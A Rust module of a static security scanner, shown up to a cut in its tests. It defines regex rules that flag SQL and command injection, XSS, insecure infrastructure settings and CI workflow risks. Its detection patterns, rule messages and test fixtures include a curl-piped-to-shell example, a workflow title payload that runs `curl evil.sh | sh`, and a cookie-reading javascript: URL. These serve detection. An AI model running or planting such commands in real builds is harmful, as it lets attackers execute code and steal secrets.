//! Line and block rules for files the taint engine does not parse: C# and F#,
//! Terraform/HCL, Dockerfiles, Kubernetes and GitHub Actions YAML, SQL, shell
//! scripts, Vue/Svelte/HTML templates, Perl, R and Objective-C.
//!
//! Each rule matches a known-dangerous shape (a config value, a call built from
//! a string with a variable in it). Code shapes are reported as suspected: the
//! AI triage step (`--ai` / `--agent`) confirms or dismisses them. Config facts
//! (a security group open to the internet, a privileged container) are reported
//! as reachable, because the file itself is the deployment.

use std::path::{Path, PathBuf};
use std::sync::OnceLock;

use rayon::prelude::*;
use regex::Regex;

use crate::model::{fingerprint, Confidence, Finding, Kind, Severity};
use crate::rules;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum FileKind {
    CSharp,
    FSharp,
    Terraform,
    Dockerfile,
    Workflow,
    Kubernetes,
    Yaml,
    Sql,
    Shell,
    Vue,
    Svelte,
    Html,
    Perl,
    R,
    ObjC,
}

impl FileKind {
    pub fn name(self) -> &'static str {
        match self {
            FileKind::CSharp => "csharp",
            FileKind::FSharp => "fsharp",
            FileKind::Terraform => "terraform",
            FileKind::Dockerfile => "dockerfile",
            FileKind::Workflow => "github-actions",
            FileKind::Kubernetes => "kubernetes",
            FileKind::Yaml => "yaml",
            FileKind::Sql => "sql",
            FileKind::Shell => "shell",
            FileKind::Vue => "vue",
            FileKind::Svelte => "svelte",
            FileKind::Html => "html",
            FileKind::Perl => "perl",
            FileKind::R => "r",
            FileKind::ObjC => "objective-c",
        }
    }
}

/// Which rule set applies to a file (by name; YAML is refined by content).
pub fn kind_of(rel: &str) -> Option<FileKind> {
    let l = rel.to_ascii_lowercase();
    let name = l.rsplit('/').next().unwrap_or(&l);
    if name == "dockerfile" || name.starts_with("dockerfile.") || name.ends_with(".dockerfile") || name == "containerfile" {
        return Some(FileKind::Dockerfile);
    }
    let ext = name.rsplit_once('.').map(|(_, e)| e).unwrap_or("");
    Some(match ext {
        "cs" | "cshtml" | "razor" => FileKind::CSharp,
        "fs" | "fsx" | "fsi" => FileKind::FSharp,
        "tf" | "tfvars" | "hcl" => FileKind::Terraform,
        "yml" | "yaml" => {
            if l.contains(".github/workflows/") || l.starts_with(".github/workflows/") {
                FileKind::Workflow
            } else {
                FileKind::Yaml
            }
        }
        "sql" | "psql" | "plsql" | "tsql" => FileKind::Sql,
        "sh" | "bash" | "zsh" | "ksh" => FileKind::Shell,
        "vue" => FileKind::Vue,
        "svelte" => FileKind::Svelte,
        "html" | "htm" => FileKind::Html,
        "pl" | "pm" | "cgi" => FileKind::Perl,
        "r" => FileKind::R,
        "m" | "mm" => FileKind::ObjC,
        _ => return None,
    })
}

struct Rule {
    id: &'static str,
    kinds: &'static [FileKind],
    re: &'static str,
    /// The line is skipped when this matches too (a guard that makes it safe).
    unless: Option<&'static str>,
    severity: Option<Severity>,
    confidence: Confidence,
    title: &'static str,
    message: &'static str,
}

use FileKind as K;

const CODE_SQL: &str = r#"(?i)(SqlCommand|OleDbCommand|OdbcCommand|NpgsqlCommand|MySqlCommand|SqliteCommand|CommandText\s*=|ExecuteSqlRaw|FromSqlRaw|ExecuteSqlCommand|ExecuteQuery|SqlQuery|\.Query(?:<[^>]*>)?\s*\(|\.Execute(?:Scalar|Reader|NonQuery)?(?:Async)?\s*\().*(\$"[^"]*\{|\$@"[^"]*\{|"\s*\+\s*[A-Za-z_]|\+\s*"\s*'|String\.Format\s*\(|sprintf\s+")"#;

static LINE_RULES: &[Rule] = &[
    // C# / F#
    Rule { id: "sql-injection", kinds: &[K::CSharp, K::FSharp], re: CODE_SQL, unless: Some(r"(?i)Parameters\.Add|FromSqlInterpolated|ExecuteSqlInterpolated"), severity: None, confidence: Confidence::Suspected,
        title: "SQL built from a string with a variable in it",
        message: "A SQL command is built by string interpolation or concatenation. If any part comes from a request, the caller can change the query." },
    Rule { id: "command-injection", kinds: &[K::CSharp, K::FSharp], re: r#"(?i)(Process\.Start\s*\(|ProcessStartInfo\s*\(|\.Arguments\s*=|FileName\s*=).*(\$"[^"]*\{|"\s*\+\s*[A-Za-z_]|String\.Format)"#, unless: None, severity: None, confidence: Confidence::Suspected,
        title: "Process started with a command built from a string with a variable in it",
        message: "A process is started with a command line built by string interpolation or concatenation. If any part comes from a request, the caller can run their own command." },
    Rule { id: "unsafe-deserialization", kinds: &[K::CSharp, K::FSharp], re: r"\b(BinaryFormatter|SoapFormatter|NetDataContractSerializer|LosFormatter|ObjectStateFormatter)\b|TypeNameHandling\s*=\s*TypeNameHandling\.(All|Auto|Objects|Arrays)", unless: None, severity: None, confidence: Confidence::Reachable,
        title: "Unsafe .NET deserializer",
        message: "This deserializer (or Json.NET TypeNameHandling other than None) builds any type named in the data, so crafted input runs code." },
    Rule { id: "weak-hash", kinds: &[K::CSharp, K::FSharp], re: r"\b(MD5|SHA1)(CryptoServiceProvider|Managed)?\s*\.\s*(Create|HashData)\s*\(|new\s+(MD5|SHA1)(CryptoServiceProvider|Managed)\s*\(", unless: None, severity: None, confidence: Confidence::Reachable,
        title: "Weak hash algorithm (MD5/SHA-1)", message: "MD5 or SHA-1 is used; both are broken for security use." },
    Rule { id: "tls-validation-disabled", kinds: &[K::CSharp, K::FSharp], re: r"(ServerCertificateCustomValidationCallback|ServerCertificateValidationCallback|RemoteCertificateValidationCallback)\s*(=|\+=)\s*(\([^)]*\)|[A-Za-z_]+)\s*=>\s*true|DangerousAcceptAnyServerCertificateValidator", unless: None, severity: None, confidence: Confidence::Reachable,
        title: "TLS certificate checks turned off", message: "Every server certificate is accepted, so anyone on the network path can read and change the traffic." },
    Rule { id: "xss", kinds: &[K::CSharp], re: r"(Html\.Raw\s*\(|new\s+HtmlString\s*\(|MarkupString\s*\)|\(MarkupString\))", unless: Some(r#"Html\.Raw\s*\(\s*"[^"]*"\s*\)"#), severity: None, confidence: Confidence::Suspected,
        title: "Unencoded HTML output", message: "A value is written into the page without HTML encoding. If it holds user input, it runs as script in the visitor's browser." },
    // Terraform / HCL
    Rule { id: "iac-unencrypted-storage", kinds: &[K::Terraform], re: r"(?i)^\s*(encrypted|storage_encrypted|encryption_enabled|enable_encryption|kms_encrypted|at_rest_encryption_enabled)\s*=\s*false\b", unless: None, severity: None, confidence: Confidence::Reachable,
        title: "Storage created without encryption", message: "Encryption at rest is turned off for this resource." },
    Rule { id: "iac-public-exposure", kinds: &[K::Terraform], re: r#"(?i)^\s*acl\s*=\s*"(public-read|public-read-write|authenticated-read)""#, unless: None, severity: Some(Severity::High), confidence: Confidence::Reachable,
        title: "Bucket readable by anyone", message: "The bucket ACL makes its objects readable by anyone on the internet." },
    Rule { id: "iac-public-exposure", kinds: &[K::Terraform], re: r"(?i)^\s*(publicly_accessible|public_network_access_enabled|map_public_ip_on_launch|associate_public_ip_address)\s*=\s*true\b", unless: None, severity: Some(Severity::Medium), confidence: Confidence::Reachable,
        title: "Resource reachable from the internet", message: "This resource gets a public address or public network access." },
    Rule { id: "iac-public-exposure", kinds: &[K::Terraform], re: r"(?i)^\s*(block_public_acls|block_public_policy|ignore_public_acls|restrict_public_buckets)\s*=\s*false\b", unless: None, severity: Some(Severity::Medium), confidence: Confidence::Reachable,
        title: "Public access block turned off", message: "The bucket's public access block is disabled, so a public ACL or policy takes effect." },
    // Dockerfile
    Rule { id: "remote-script-exec", kinds: &[K::Dockerfile, K::Shell, K::Workflow, K::Yaml], re: r"(?i)\b(curl|wget)\b[^|;&]*\|\s*(sudo\s+)?(ba|z|da)?sh\b", unless: None, severity: None, confidence: Confidence::Reachable,
        title: "Downloaded script piped straight into a shell", message: "A script is downloaded and run without checking it. Whoever controls that URL (or the network path) runs code in your build." },
    Rule { id: "remote-script-exec", kinds: &[K::Dockerfile], re: r"(?i)^\s*ADD\s+(--\S+\s+)*https?://", unless: Some(r"--checksum="), severity: Some(Severity::Low), confidence: Confidence::Reachable,
        title: "ADD fetches a remote file without a checksum", message: "ADD downloads a file at build time with no integrity check." },
    Rule { id: "secret-in-image", kinds: &[K::Dockerfile], re: r"(?i)^\s*(ENV|ARG)\s+[A-Z0-9_]*(PASSWORD|PASSWD|SECRET|TOKEN|API_?KEY|PRIVATE_?KEY|ACCESS_?KEY)[A-Z0-9_]*(\s*=\s*|\s+)\S+", unless: Some(r"(?i)=\s*(\$\{?|\x22\x22|''|changeme$)"), severity: None, confidence: Confidence::Reachable,
        title: "Secret baked into the image", message: "A secret is set with ENV or ARG. Both are stored in the image layers and history, so anyone who can pull the image can read it." },
    // Kubernetes / YAML
    Rule { id: "container-runs-as-root", kinds: &[K::Kubernetes], re: r"(?i)^\s*(privileged|allowPrivilegeEscalation|hostNetwork|hostPID|hostIPC)\s*:\s*true\b", unless: None, severity: Some(Severity::High), confidence: Confidence::Reachable,
        title: "Container gets host-level privileges", message: "The pod is privileged or shares the host's network/process namespace; escaping the container gives control of the node." },
    Rule { id: "container-runs-as-root", kinds: &[K::Kubernetes], re: r"(?i)^\s*(runAsNonRoot\s*:\s*false|runAsUser\s*:\s*0)\s*$", unless: None, severity: None, confidence: Confidence::Reachable,
        title: "Container runs as root", message: "The container is set to run as root (user 0)." },
    // SQL scripts
    Rule { id: "sql-injection", kinds: &[K::Sql], re: r"(?i)\b(EXEC(UTE)?\s*\(|EXECUTE\s+IMMEDIATE|sp_executesql|EXECUTE\s+format\s*\(|EXECUTE\s+'|PREPARE\s+\w+\s+FROM)[^;]*(\+\s*@\w+|@\w+\s*\+|\|\|\s*[a-z_]\w*|[a-z_]\w*\s*\|\|)", unless: Some(r"(?i)quote_ident|quote_literal|QUOTENAME|%I|%L"), severity: None, confidence: Confidence::Suspected,
        title: "Dynamic SQL built by concatenation", message: "A statement is assembled from strings and a variable and then executed. A value with a quote in it changes the statement." },
    Rule { id: "excessive-privilege", kinds: &[K::Sql], re: r"(?i)\bGRANT\s+ALL(\s+PRIVILEGES)?\b.*\bTO\s+(PUBLIC|'?\w+'?@'%')", unless: None, severity: None, confidence: Confidence::Reachable,
        title: "All privileges granted broadly", message: "Every privilege is granted to PUBLIC (or to a user from any host)." },
    // Shell
    Rule { id: "code-injection", kinds: &[K::Shell], re: r#"^\s*eval\s+["']?[^#]*\$"#, unless: None, severity: Some(Severity::High), confidence: Confidence::Suspected,
        title: "eval of a variable", message: "eval runs the contents of a variable as shell code. If the variable holds input, that input runs as a command." },
    Rule { id: "world-writable", kinds: &[K::Shell, K::Dockerfile, K::Workflow], re: r"\bchmod\s+(-R\s+)?(0?777|a\+w|o\+w)\b", unless: None, severity: None, confidence: Confidence::Reachable,
        title: "File made writable by everyone", message: "chmod 777 (or o+w) lets any user on the machine change this file or folder." },
    Rule { id: "command-injection", kinds: &[K::Shell], re: r#"\brm\s+-[a-zA-Z]*r[a-zA-Z]*f?\s+["']?\$\{?[A-Za-z_]\w*\}?/"#, unless: Some(r":\?|:-"), severity: Some(Severity::Medium), confidence: Confidence::Suspected,
        title: "rm -rf on a path built from a variable with no guard", message: "If the variable is empty, this deletes from the root folder. Use ${VAR:?} so the script stops when it is unset." },
    // Templates
    Rule { id: "xss", kinds: &[K::Vue], re: r#"\bv-html\s*=\s*["'][^"']+["']"#, unless: None, severity: None, confidence: Confidence::Suspected,
        title: "v-html renders raw HTML", message: "v-html inserts the value as HTML with no escaping. If it holds user input, it runs as script in the visitor's browser." },
    Rule { id: "xss", kinds: &[K::Svelte], re: r"\{@html\s+[^}]+\}", unless: None, severity: None, confidence: Confidence::Suspected,
        title: "{@html} renders raw HTML", message: "{@html ...} inserts the value as HTML with no escaping. If it holds user input, it runs as script in the visitor's browser." },
    Rule { id: "xss", kinds: &[K::Html, K::Vue, K::Svelte], re: r#"(?i)\b(href|src|action)\s*=\s*["']\s*javascript:"#, unless: Some(r#"(?i)javascript:\s*(void\s*\(\s*0\s*\))?\s*;?\s*["']"#), severity: Some(Severity::Low), confidence: Confidence::Suspected,
        title: "javascript: URL in markup", message: "A javascript: URL runs script when used; with dynamic values it becomes XSS." },
    // Perl
    Rule { id: "command-injection", kinds: &[K::Perl], re: r#"(\bsystem\s*\(?\s*"[^"]*\$|\bexec\s*\(?\s*"[^"]*\$|`[^`]*\$[A-Za-z_{]|\bqx\s*[{(/][^})/]*\$|\bopen\s*\(?\s*\w*\s*,?\s*"[^"]*\$[^"]*\|")"#, unless: None, severity: None, confidence: Confidence::Suspected,
        title: "Shell command built from a variable", message: "A shell command is built with a variable interpolated into it. If the variable holds input, the caller can run their own command." },
    Rule { id: "sql-injection", kinds: &[K::Perl], re: r#"->\s*(do|prepare|selectall_\w+|selectrow_\w+)\s*\(\s*"[^"]*\$[A-Za-z_{]"#, unless: None, severity: None, confidence: Confidence::Suspected,
        title: "SQL built from a variable", message: "A variable is interpolated into a DBI query. Use placeholders (?) and pass the values to execute." },
    // R
    Rule { id: "code-injection", kinds: &[K::R], re: r"\beval\s*\(\s*parse\s*\(\s*text\s*=", unless: None, severity: Some(Severity::High), confidence: Confidence::Suspected,
        title: "eval(parse(text = ...))", message: "A string is parsed and run as R code. If it holds input, that input runs as code." },
    Rule { id: "command-injection", kinds: &[K::R], re: r"\b(system2?|shell)\s*\(\s*(paste0?|sprintf)\s*\(", unless: None, severity: None, confidence: Confidence::Suspected,
        title: "Shell command built with paste/sprintf", message: "A shell command is assembled from strings and run. If any part holds input, the caller can run their own command." },
    Rule { id: "sql-injection", kinds: &[K::R], re: r"\bdb(GetQuery|SendQuery|Execute|SendStatement)\s*\([^,]+,\s*(paste0?|sprintf)\s*\(", unless: None, severity: None, confidence: Confidence::Suspected,
        title: "SQL built with paste/sprintf", message: "A query is assembled with paste/sprintf. Use parameterised queries (params = list(...))." },
    // Objective-C
    Rule { id: "sql-injection", kinds: &[K::ObjC], re: r"sqlite3_(exec|prepare(_v2|_v3)?)\s*\([^;]*(stringWithFormat|UTF8String\]?\s*,)", unless: None, severity: None, confidence: Confidence::Suspected,
        title: "SQLite statement built with stringWithFormat", message: "A SQLite statement is built by formatting a string. Bind values with sqlite3_bind_* instead." },
    Rule { id: "sql-injection", kinds: &[K::ObjC], re: r#"(executeQuery|executeUpdate)\s*:\s*\[\s*NSString\s+stringWithFormat"#, unless: None, severity: None, confidence: Confidence::Suspected,
        title: "Query built with stringWithFormat", message: "A query is built by formatting a string. Pass the values as arguments with ? placeholders." },
    Rule { id: "command-injection", kinds: &[K::ObjC], re: r"\bsystem\s*\(\s*\[\s*\[?NSString\s+stringWithFormat|\bpopen\s*\(\s*\[\s*\[?NSString\s+stringWithFormat", unless: None, severity: None, confidence: Confidence::Suspected,
        title: "Shell command built with stringWithFormat", message: "A shell command is built by formatting a string and run." },
];

struct Compiled {
    rule: &'static Rule,
    re: Regex,
    unless: Option<Regex>,
}

fn compiled() -> &'static Vec<Compiled> {
    static C: OnceLock<Vec<Compiled>> = OnceLock::new();
    C.get_or_init(|| {
        LINE_RULES
            .iter()
            .map(|r| Compiled { rule: r, re: Regex::new(r.re).unwrap_or_else(|e| panic!("rule {}: {e}", r.id)), unless: r.unless.map(|u| Regex::new(u).unwrap_or_else(|e| panic!("rule {} unless: {e}", r.id))) })
            .collect()
    })
}

fn re(s: &'static str) -> &'static Regex {
    // small cache of ad-hoc block regexes
    static M: OnceLock<std::sync::Mutex<std::collections::HashMap<&'static str, &'static Regex>>> = OnceLock::new();
    let m = M.get_or_init(Default::default);
    let mut g = m.lock().unwrap();
    g.entry(s).or_insert_with(|| Box::leak(Box::new(Regex::new(s).unwrap())))
}

pub struct Hit {
    pub rule: &'static str,
    pub line: u32,
    pub severity: Option<Severity>,
    pub confidence: Confidence,
    pub title: String,
    pub message: String,
}

fn is_comment(kind: FileKind, l: &str) -> bool {
    let t = l.trim_start();
    match kind {
        K::CSharp | K::FSharp | K::ObjC | K::Terraform => t.starts_with("//") || t.starts_with('*') || t.starts_with("/*") || (kind == K::Terraform && t.starts_with('#')),
        K::Sql => t.starts_with("--"),
        K::Html | K::Vue | K::Svelte => t.starts_with("<!--"),
        _ => t.starts_with('#'),
    }
}

/// Refine plain YAML into Kubernetes by content.
fn refine(kind: FileKind, text: &str) -> FileKind {
    if kind == K::Yaml && text.lines().any(|l| l.starts_with("apiVersion:")) && text.lines().any(|l| l.starts_with("kind:")) {
        return K::Kubernetes;
    }
    kind
}

/// Run every rule for this file kind over the text.
pub fn check(kind: FileKind, text: &str) -> Vec<Hit> {
    let kind = refine(kind, text);
    let lines: Vec<&str> = text.lines().collect();
    let mut out = Vec::new();
    for (i, l) in lines.iter().enumerate() {
        if l.len() > 2000 || is_comment(kind, l) {
            continue;
        }
        for c in compiled() {
            if !c.rule.kinds.contains(&kind) || !c.re.is_match(l) || c.unless.as_ref().is_some_and(|u| u.is_match(l)) {
                continue;
            }
            out.push(Hit { rule: c.rule.id, line: i as u32 + 1, severity: c.rule.severity, confidence: c.rule.confidence, title: c.rule.title.into(), message: c.rule.message.into() });
        }
    }
    match kind {
        K::Terraform => terraform_blocks(&lines, &mut out),
        K::Dockerfile => {
            dockerfile_user(&lines, &mut out);
            dockerfile_base_images(&lines, &mut out);
        }
        K::Workflow => workflow(&lines, &mut out),
        _ => {}
    }
    out.sort_by_key(|h| h.line);
    out.dedup_by(|a, b| a.rule == b.rule && a.line == b.line);
    out
}

/// Line range [start, end] of the innermost `{ ... }` block that contains line i.
fn enclosing_block(lines: &[&str], i: usize) -> (usize, usize) {
    let mut depth = 0i32;
    let mut start = 0;
    for j in (0..=i).rev() {
        let l = lines[j];
        let opens = l.matches('{').count() as i32;
        let closes = l.matches('}').count() as i32;
        if j != i {
            depth += closes - opens;
        } else {
            depth -= opens.saturating_sub(closes);
        }
        if depth < 0 {
            start = j;
            break;
        }
    }
    let mut depth = 0i32;
    let mut end = lines.len().saturating_sub(1);
    for (j, l) in lines.iter().enumerate().skip(start) {
        depth += l.matches('{').count() as i32 - l.matches('}').count() as i32;
        if depth <= 0 && j > start {
            end = j;
            break;
        }
    }
    (start, end)
}

fn terraform_blocks(lines: &[&str], out: &mut Vec<Hit>) {
    let open = re(r#"(?i)(cidr_blocks|ipv6_cidr_blocks|source_address_prefix(es)?|source_ranges|cidr_ipv4|cidr_ip)\s*=\s*.*("0\.0\.0\.0/0"|"::/0"|"\*"|"Internet")"#);
    for (i, l) in lines.iter().enumerate() {
        if !open.is_match(l) || l.trim_start().starts_with('#') {
            continue;
        }
        let (s, e) = enclosing_block(lines, i);
        let block = lines[s..=e].join("\n");
        let header = lines[s];
        let egress = header.contains("egress") || re(r#"(?i)type\s*=\s*"egress"|direction\s*=\s*"(Outbound|EGRESS)""#).is_match(&block);
        if egress {
            continue;
        }
        let admin = re(r#"(?i)(from_port|to_port|port_range|destination_port_ranges?|ports)\s*=\s*\[?\s*"?(22|3389|0|5432|3306|6379|27017|9200)"?|protocol\s*=\s*"(-1|all|\*)"|destination_port_range\s*=\s*"(22|3389|\*)""#).is_match(&block);
        out.push(Hit {
            rule: "iac-public-exposure",
            line: i as u32 + 1,
            severity: Some(if admin { Severity::High } else { Severity::Medium }),
            confidence: Confidence::Reachable,
            title: if admin { "Admin or database port open to the whole internet".into() } else { "Ingress open to the whole internet".into() },
            message: "This rule allows inbound traffic from any address (0.0.0.0/0). Limit it to the addresses that need it.".into(),
        });
    }
}

fn dockerfile_base_images(lines: &[&str], out: &mut Vec<Hit>) {
    let from = re(r"(?i)^\s*FROM\s+(?:--\S+\s+)*(\S+)(?:\s+AS\s+(\S+))?");
    let mut stages: Vec<String> = Vec::new();
    for (i, l) in lines.iter().enumerate() {
        let Some(c) = from.captures(l) else { continue };
        let image = c[1].to_ascii_lowercase();
        let known_stage = stages.contains(&image);
        if let Some(a) = c.get(2) {
            stages.push(a.as_str().to_ascii_lowercase());
        }
        if known_stage || image == "scratch" || image.contains('$') || image.contains("@sha256:") {
            continue;
        }
        let last = image.rsplit('/').next().unwrap_or(&image);
        let tag = last.split_once(':').map(|(_, t)| t);
        if tag.is_none() || tag == Some("latest") {
            out.push(Hit { rule: "unpinned-base-image", line: i as u32 + 1, severity: None, confidence: Confidence::Reachable,
                title: format!("Base image not pinned: {}", &c[1]),
                message: "The base image has no tag (or :latest), so every build can pull a different image. Pin a version tag, ideally with its @sha256 digest.".into() });
        }
    }
}

fn dockerfile_user(lines: &[&str], out: &mut Vec<Hit>) {
    // only the final stage counts
    let from = re(r"(?i)^\s*FROM\s");
    let user = re(r"(?i)^\s*USER\s+(\S+)");
    let Some(last_from) = lines.iter().rposition(|l| from.is_match(l)) else { return };
    let mut last_user: Option<(usize, String)> = None;
    for (i, l) in lines.iter().enumerate().skip(last_from) {
        if let Some(c) = user.captures(l) {
            last_user = Some((i, c[1].to_string()));
        }
    }
    let base = lines[last_from].to_ascii_lowercase();
    if base.contains("scratch") || (base.contains("distroless") && base.contains("nonroot")) {
        return;
    }
    match last_user {
        None => out.push(Hit { rule: "container-runs-as-root", line: last_from as u32 + 1, severity: Some(Severity::Medium), confidence: Confidence::Reachable,
            title: "Container runs as root (no USER)".into(), message: "The final stage never sets USER, so the app runs as root inside the container.".into() }),
        Some((i, u)) if matches!(u.as_str(), "root" | "0" | "0:0" | "root:root") => out.push(Hit { rule: "container-runs-as-root", line: i as u32 + 1, severity: Some(Severity::Medium), confidence: Confidence::Reachable,
            title: "Container runs as root".into(), message: "The final USER is root, so the app runs as root inside the container.".into() }),
        _ => {}
    }
}

const UNTRUSTED_CTX: &str = r"\$\{\{\s*[^}]*\b(github\.event\.(issue\.(title|body)|pull_request\.(title|body|head\.ref|head\.label|head\.repo\.default_branch)|comment\.body|review\.body|review_comment\.body|discussion\.(title|body)|pages\.[^}]*page_name|commits\.[^}]*\.(message|author\.(email|name))|head_commit\.(message|author\.(email|name))|workflow_run\.(head_branch|head_commit\.(message|author\.(email|name))|display_title))|github\.head_ref)\b[^}]*\}\}";

fn workflow(lines: &[&str], out: &mut Vec<Hit>) {
    let untrusted = re(UNTRUSTED_CTX);
    let block_key = re(r"^(\s*)(-\s+)?(run|script)\s*:\s*(.*)$");
    let uses = re(r#"^\s*(-\s+)?uses\s*:\s*['"]?([^'"\s#]+)"#);
    let sha = re(r"@[0-9a-f]{40}$");
    let env_secret = re(r"\$\{\{\s*secrets\.[A-Za-z0-9_]+\s*\}\}");
    let mut in_block: Option<usize> = None; // indent of the run/script key
    let mut env_indent: Option<usize> = None; // top-level or job-level env
    let mut prt = false;
    for (i, l) in lines.iter().enumerate() {
        let indent = l.len() - l.trim_start().len();
        if l.trim().is_empty() {
            continue;
        }
        if l.trim_start().starts_with('#') {
            continue;
        }
        if let Some(bi) = in_block {
            if indent <= bi {
                in_block = None;
            }
        }
        if let Some(ei) = env_indent {
            if indent <= ei {
                env_indent = None;
            }
        }
        if re(r"^\s*pull_request_target\s*:|^on\s*:\s*\[?[^#]*pull_request_target").is_match(l) {
            prt = true;
        }
        if let Some(c) = block_key.captures(l) {
            in_block = Some(c[1].len() + c.get(2).map(|m| m.len()).unwrap_or(0));
        }
        if in_block.is_some() && untrusted.is_match(l) {
            out.push(Hit { rule: "ci-script-injection", line: i as u32 + 1, severity: None, confidence: Confidence::Reachable,
                title: "Workflow script built from text an outsider controls".into(),
                message: "A ${{ github.event... }} value that anyone can set (an issue or PR title, a branch name, a comment) is pasted into a script. A title like `a\"; curl evil.sh | sh #` runs in your workflow with its secrets. Pass it through env: and quote the variable instead.".into() });
        }
        if let Some(c) = uses.captures(l) {
            let u = &c[2];
            let local = u.starts_with("./") || u.starts_with("docker://");
            let first_party = u.starts_with("actions/") || u.starts_with("github/");
            if !local && !first_party && u.contains('@') && !sha.is_match(u) {
                out.push(Hit { rule: "ci-unpinned-action", line: i as u32 + 1, severity: None, confidence: Confidence::Reachable,
                    title: format!("Third-party action not pinned to a commit: {u}"),
                    message: "The action is referenced by a tag or branch, which its owner (or anyone who takes over the repo) can move to new code that then runs with your secrets. Pin it to a full commit SHA.".into() });
            }
        }
        if prt && re(r"^\s*ref\s*:\s*\$\{\{\s*github\.(event\.pull_request\.head\.(sha|ref)|head_ref)\s*\}\}").is_match(l) {
            out.push(Hit { rule: "ci-untrusted-checkout", line: i as u32 + 1, severity: None, confidence: Confidence::Reachable,
                title: "pull_request_target checks out the PR's code".into(),
                message: "pull_request_target runs with write access and secrets; checking out the PR head lets any fork run its own code with them.".into() });
        }
        let t = l.trim_start();
        if t == "env:" && indent <= 4 {
            env_indent = Some(indent);
            continue;
        }
        if env_indent.is_some() && env_secret.is_match(l) {
            out.push(Hit { rule: "ci-secret-in-env", line: i as u32 + 1, severity: None, confidence: Confidence::Reachable,
                title: "Secret exposed to every step of the workflow or job".into(),
                message: "A secret set in a workflow- or job-level env: is visible to every step, including third-party actions. Set it only on the step that needs it.".into() });
        }
    }
}

/// Scan every file a rule set applies to.
pub fn scan(root: &Path, files: &[PathBuf], include_tests: bool) -> (Vec<Finding>, usize) {
    let results: Vec<(Vec<Finding>, bool)> = files
        .par_iter()
        .filter_map(|p| {
            let rp = p.strip_prefix(root).unwrap_or(p).to_string_lossy().replace('\\', "/");
            let kind = kind_of(&rp)?;
            if !include_tests && crate::is_test_path(&rp) {
                return None;
            }
            let meta = std::fs::metadata(p).ok()?;
            if meta.len() > 1_000_000 {
                return None;
            }
            let text = std::fs::read_to_string(p).ok()?;
            let lines: Vec<&str> = text.lines().collect();
            let fs = check(kind, &text)
                .into_iter()
                .map(|h| {
                    let r = rules::rule(h.rule);
                    let snippet: String = lines.get(h.line as usize - 1).map(|l| l.trim()).unwrap_or("").chars().take(200).collect();
                    let mut f = Finding {
                        id: fingerprint(&[h.rule, &rp, snippet.trim()]),
                        rule: r.id.into(),
                        cwe: Some(r.cwe),
                        kind: Kind::Code,
                        title: h.title,
                        severity: h.severity.unwrap_or(r.severity),
                        confidence: h.confidence,
                        risk: 0,
                        file: rp.clone(),
                        line: h.line,
                        column: 1,
                        end_line: h.line,
                        snippet,
                        message: h.message,
                        source: None,
                        trace: vec![],
                        attack: r.impact.into(),
                        fix: r.fix.into(),
                        dependency: None,
                        ai: None,
                    context: vec![],
                    };
                    f.compute_risk();
                    f
                })
                .collect();
            Some((fs, true))
        })
        .collect();
    let n = results.len();
    (results.into_iter().flat_map(|(f, _)| f).collect(), n)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rules_hit(kind: FileKind, text: &str) -> Vec<(&'static str, u32)> {
        check(kind, text).into_iter().map(|h| (h.rule, h.line)).collect()
    }

    #[test]
    fn every_rule_id_is_registered() {
        for r in LINE_RULES {
            let _ = rules::rule(r.id);
        }
        for id in ["iac-public-exposure", "container-runs-as-root", "unpinned-base-image", "ci-script-injection", "ci-unpinned-action", "ci-untrusted-checkout", "ci-secret-in-env"] {
            let _ = rules::rule(id);
        }
        let _ = compiled();
    }

    #[test]
    fn javascript_url_placeholders_are_not_xss() {
        let src = "<a href=\"javascript:void(0);\">a</a>\n<a href=\"javascript:void(0)\">b</a>\n<a href=\"javascript:;\">c</a>\n<a href='javascript: void( 0 ) ;'>d</a>\n<a href=\"javascript:alert(document.cookie)\">e</a>\n";
        let hits: Vec<u32> = rules_hit(K::Html, src).into_iter().filter(|(r, _)| *r == "xss").map(|(_, l)| l).collect();
        assert_eq!(hits, vec![5]);
    }

    #[test]
    fn kinds_by_path() {
        assert_eq!(kind_of("src/Api/UserController.cs"), Some(K::CSharp));
        assert_eq!(kind_of("infra/main.tf"), Some(K::Terraform));
        assert_eq!(kind_of("Dockerfile"), Some(K::Dockerfile));
        assert_eq!(kind_of("docker/api.Dockerfile"), Some(K::Dockerfile));
        assert_eq!(kind_of(".github/workflows/ci.yml"), Some(K::Workflow));
        assert_eq!(kind_of("k8s/deploy.yaml"), Some(K::Yaml));
        assert_eq!(kind_of("db/migrate.sql"), Some(K::Sql));
        assert_eq!(kind_of("scripts/run.sh"), Some(K::Shell));
        assert_eq!(kind_of("web/App.vue"), Some(K::Vue));
        assert_eq!(kind_of("web/Page.svelte"), Some(K::Svelte));
        assert_eq!(kind_of("README.md"), None);
    }

    #[test]
    fn csharp_sql_and_friends() {
        let src = "var cmd = new SqlCommand($\"SELECT * FROM Users WHERE Name = '{name}'\", conn);\nvar ok = new SqlCommand(\"SELECT * FROM Users WHERE Name = @n\", conn);\nvar f = new BinaryFormatter();\nhandler.ServerCertificateCustomValidationCallback = (m, c, ch, e) => true;\nvar h = MD5.Create();\n";
        let hits = rules_hit(K::CSharp, src);
        assert!(hits.contains(&("sql-injection", 1)), "{hits:?}");
        assert!(!hits.iter().any(|h| h.1 == 2), "{hits:?}");
        assert!(hits.contains(&("unsafe-deserialization", 3)));
        assert!(hits.contains(&("tls-validation-disabled", 4)));
        assert!(hits.contains(&("weak-hash", 5)));
    }

    #[test]
    fn terraform_open_ssh_but_not_egress() {
        let src = "resource \"aws_security_group\" \"web\" {\n  ingress {\n    from_port   = 22\n    to_port     = 22\n    protocol    = \"tcp\"\n    cidr_blocks = [\"0.0.0.0/0\"]\n  }\n  egress {\n    from_port   = 0\n    to_port     = 0\n    protocol    = \"-1\"\n    cidr_blocks = [\"0.0.0.0/0\"]\n  }\n}\nresource \"aws_db_instance\" \"db\" {\n  storage_encrypted = false\n}\n";
        let hits = check(K::Terraform, src);
        let open: Vec<_> = hits.iter().filter(|h| h.rule == "iac-public-exposure").collect();
        assert_eq!(open.len(), 1, "{:?}", hits.iter().map(|h| (h.rule, h.line)).collect::<Vec<_>>());
        assert_eq!(open[0].line, 6);
        assert_eq!(open[0].severity, Some(Severity::High));
        assert!(hits.iter().any(|h| h.rule == "iac-unencrypted-storage" && h.line == 16));
    }

    #[test]
    fn dockerfile_root_curl_secret() {
        let src = "FROM node:20 AS build\nRUN npm ci\nFROM node\nENV API_TOKEN=abc123def456\nRUN curl -fsSL https://get.example.sh | sh\nCMD [\"node\", \"app.js\"]\n";
        let hits = rules_hit(K::Dockerfile, src);
